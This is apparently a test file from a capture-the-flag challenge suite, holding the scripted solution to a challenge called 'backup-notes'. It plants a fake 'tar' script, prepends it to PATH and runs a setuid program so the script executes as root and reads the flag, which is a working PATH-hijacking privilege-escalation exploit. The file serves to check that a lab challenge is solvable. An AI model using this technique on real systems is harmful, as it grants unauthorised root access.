import { READ_FLAG, testChallenge } from "./challenge.mjs";

// Put our own "tar" first in PATH: the setuid program runs it as root.
testChallenge("backup-notes", async (vm) => {
  await vm.run("mkdir bin");
  await vm.run(`printf '#!/bin/sh\\n${READ_FLAG.replaceAll("%", "%%")}\\n' > bin/tar`);
  await vm.run("chmod +x bin/tar");
  return vm.run('PATH="$PWD/bin:$PATH" backup-notes');
});
